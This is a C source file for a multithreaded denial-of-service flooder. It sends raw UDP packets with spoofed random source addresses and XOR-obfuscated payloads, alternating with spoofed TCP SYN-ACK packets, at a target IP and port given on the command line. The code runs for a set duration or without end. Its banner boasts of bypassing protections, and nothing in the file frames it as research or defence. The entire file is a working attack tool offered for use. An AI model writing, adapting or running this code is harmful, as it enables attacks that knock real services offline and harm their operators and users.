#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/udp.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <time.h>
#include <stdint.h>

#define PAYLOAD_SIZE 35
#define PACKET_SIZE (sizeof(struct iphdr) + sizeof(struct udphdr) + PAYLOAD_SIZE)
#define TCP_PACKET_SIZE (sizeof(struct iphdr) + sizeof(struct tcphdr))

unsigned short csum(unsigned short *buf, int nwords) {
    unsigned long sum = 0;
    for (; nwords > 0; nwords--)
        sum += *buf++;
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    return (unsigned short)(~sum);
}

unsigned short udp_checksum(struct iphdr *iph, struct udphdr *udph, unsigned char *payload, int payload_len) {
    struct pseudo_header {
        uint32_t src;
        uint32_t dst;
        uint8_t zero;
        uint8_t protocol;
        uint16_t udp_len;
    } psh;

    int psize = sizeof(psh) + sizeof(struct udphdr) + payload_len;
    char *buf = malloc(psize);
    if (!buf) return 0;

    psh.src = iph->saddr;
    psh.dst = iph->daddr;
    psh.zero = 0;
    psh.protocol = IPPROTO_UDP;
    psh.udp_len = htons(sizeof(struct udphdr) + payload_len);

    memcpy(buf, &psh, sizeof(psh));
    memcpy(buf + sizeof(psh), udph, sizeof(struct udphdr));
    memcpy(buf + sizeof(psh) + sizeof(struct udphdr), payload, payload_len);

    unsigned short checksum = csum((unsigned short *)buf, (psize + 1) / 2);
    free(buf);
    return checksum;
}

unsigned short tcp_checksum(struct iphdr *iph, struct tcphdr *tcph) {
    struct pseudo_header {
        uint32_t src;
        uint32_t dst;
        uint8_t zero;
        uint8_t protocol;
        uint16_t tcp_len;
    } psh;

    int tcp_len = sizeof(struct tcphdr);
    int psize = sizeof(psh) + tcp_len;
    char *buf = malloc(psize);
    if (!buf) return 0;

    psh.src = iph->saddr;
    psh.dst = iph->daddr;
    psh.zero = 0;
    psh.protocol = IPPROTO_TCP;
    psh.tcp_len = htons(tcp_len);

    memcpy(buf, &psh, sizeof(psh));
    memcpy(buf + sizeof(psh), tcph, tcp_len);

    unsigned short checksum = csum((unsigned short *)buf, (psize + 1) / 2);
    free(buf);
    return checksum;
}

const unsigned char cwt_payload[PAYLOAD_SIZE - 1] = {
    0xD2, 0x84, 0x43, 0xA1, 0x01, 0x26, 0x55, 0x54,
    0x44, 0x54, 0x01, 0x54, 0x49, 0x53, 0x53, 0x55,
    0x45, 0x52, 0x31, 0x32, 0x33, 0x34, 0x35, 0x36,
    0x37, 0x38, 0x39, 0x30, 0x61, 0x62, 0x63, 0x64,
    0x65, 0x66, 0x67, 0x68
};

void generate_payload(unsigned char *payload) {

    static const unsigned char user_agent[PAYLOAD_SIZE - 1] = 
        "User-Agent: Mozilla/5.0 (X11; Linux x86_64)";
    
    unsigned char key = rand() % 256;
    payload[0] = key;

    if (rand() % 2 == 0) {
        for (int i = 0; i < PAYLOAD_SIZE - 1; i++) {
            payload[1 + i] = cwt_payload[i] ^ key;
        }
    } else {
        for (int i = 0; i < PAYLOAD_SIZE - 1; i++) {
            payload[1 + i] = user_agent[i] ^ key;
        }
    }
}

void generate_tcp_synack(unsigned char *packet, const char *target_ip, int target_port) {
    memset(packet, 0, TCP_PACKET_SIZE);

    struct iphdr *iph = (struct iphdr *)packet;
    struct tcphdr *tcph = (struct tcphdr *)(packet + sizeof(struct iphdr));

    iph->ihl = 5;
    iph->version = 4;
    iph->tos = 0;
    iph->tot_len = htons(TCP_PACKET_SIZE);
    iph->id = rand() % 65535;
    iph->frag_off = 0;
    iph->ttl = 64;
    iph->protocol = IPPROTO_TCP;
    iph->check = 0;

    iph->saddr = rand();
    iph->daddr = inet_addr(target_ip);

    iph->check = csum((unsigned short *)iph, iph->ihl << 1);

    tcph->source = htons(rand() % 65535);
    tcph->dest = htons(target_port);
    tcph->seq = htonl(rand());
    tcph->ack_seq = htonl(rand());
    tcph->doff = 5;
    tcph->syn = 1;
    tcph->ack = 1;
    tcph->window = htons(5840);
    tcph->check = 0;
    tcph->urg_ptr = 0;

    tcph->check = tcp_checksum(iph, tcph);
}

typedef struct {
    char target_ip[INET_ADDRSTRLEN];
    int target_port;
    int pps;
    int duration;
} thread_args;

void *flood(void *arg) {
    thread_args *args = (thread_args *)arg;

    int sock_udp = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock_udp < 0) {
        perror("socket udp");
        pthread_exit(NULL);
    }

    int sock_tcp = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (sock_tcp < 0) {
        perror("socket tcp");
        close(sock_udp);
        pthread_exit(NULL);
    }

    int one = 1;
    if (setsockopt(sock_udp, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("setsockopt udp");
        close(sock_udp);
        close(sock_tcp);
        pthread_exit(NULL);
    }
    if (setsockopt(sock_tcp, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("setsockopt tcp");
        close(sock_udp);
        close(sock_tcp);
        pthread_exit(NULL);
    }

    struct sockaddr_in sin;
    sin.sin_family = AF_INET;
    sin.sin_addr.s_addr = inet_addr(args->target_ip);

    srand(time(NULL) ^ pthread_self());
    time_t start = time(NULL);

    unsigned char packet_udp[PACKET_SIZE];
    unsigned char packet_tcp[TCP_PACKET_SIZE];

    int counter = 0;

    while (args->duration == -1 || (time(NULL) - start < args->duration)) {
        if ((counter % 2) == 0) {
            memset(packet_udp, 0, PACKET_SIZE);

            struct iphdr *iph = (struct iphdr *)packet_udp;
            struct udphdr *udph = (struct udphdr *)(packet_udp + sizeof(struct iphdr));
            unsigned char *payload = packet_udp + sizeof(struct iphdr) + sizeof(struct udphdr);

            generate_payload(payload);

            iph->ihl = 5;
            iph->version = 4;
            iph->tos = 0;
            iph->tot_len = htons(PACKET_SIZE);
            iph->id = rand() % 65535;
            iph->frag_off = 0;
            iph->ttl = 64;
            iph->protocol = IPPROTO_UDP;
            iph->check = 0;
            iph->saddr = rand();
            iph->daddr = sin.sin_addr.s_addr;
            iph->check = csum((unsigned short *)iph, iph->ihl << 1);

            udph->source = htons(rand() % 65535);
            udph->dest = htons(args->target_port);
            udph->len = htons(sizeof(struct udphdr) + PAYLOAD_SIZE);
            udph->check = 0;
            udph->check = udp_checksum(iph, udph, payload, PAYLOAD_SIZE);

            sendto(sock_udp, packet_udp, PACKET_SIZE, 0, (struct sockaddr *)&sin, sizeof(sin));
        } else {
            generate_tcp_synack(packet_tcp, args->target_ip, args->target_port);
            sendto(sock_tcp, packet_tcp, TCP_PACKET_SIZE, 0, (struct sockaddr *)&sin, sizeof(sin));
        }
        counter++;
    }

    close(sock_udp);
    close(sock_tcp);
    free(args);
    pthread_exit(NULL);
}

int main(int argc, char *argv[]) {
    if (argc != 6) {
        printf("Usage: %s <ip> <port> <threads> <pps (-1 for unlimited)> <duration>\n", argv[0]);
        return 1;
    }

    char *target_ip = argv[1];
    int port = atoi(argv[2]);
    int threads = atoi(argv[3]);
    int pps = atoi(argv[4]);
    int duration = atoi(argv[5]);

    pthread_t tid[threads];

    printf("Bypassing the bypass on the bypass with a bypass: %s:%d | Threads: %d | PPS: %d | Duration: %d\n",
           target_ip, port, threads, pps, duration);

    for (int i = 0; i < threads; i++) {
        thread_args *targs = malloc(sizeof(thread_args));
        strncpy(targs->target_ip, target_ip, INET_ADDRSTRLEN);
        targs->target_port = port;
        targs->pps = (pps == -1) ? -1 : pps / threads;
        targs->duration = duration;

        if (pthread_create(&tid[i], NULL, flood, targs) != 0) {
            perror("pthread_create");
            free(targs);
        }
    }

    for (int i = 0; i < threads; i++) {
        pthread_join(tid[i], NULL);
    }

    return 0;
}
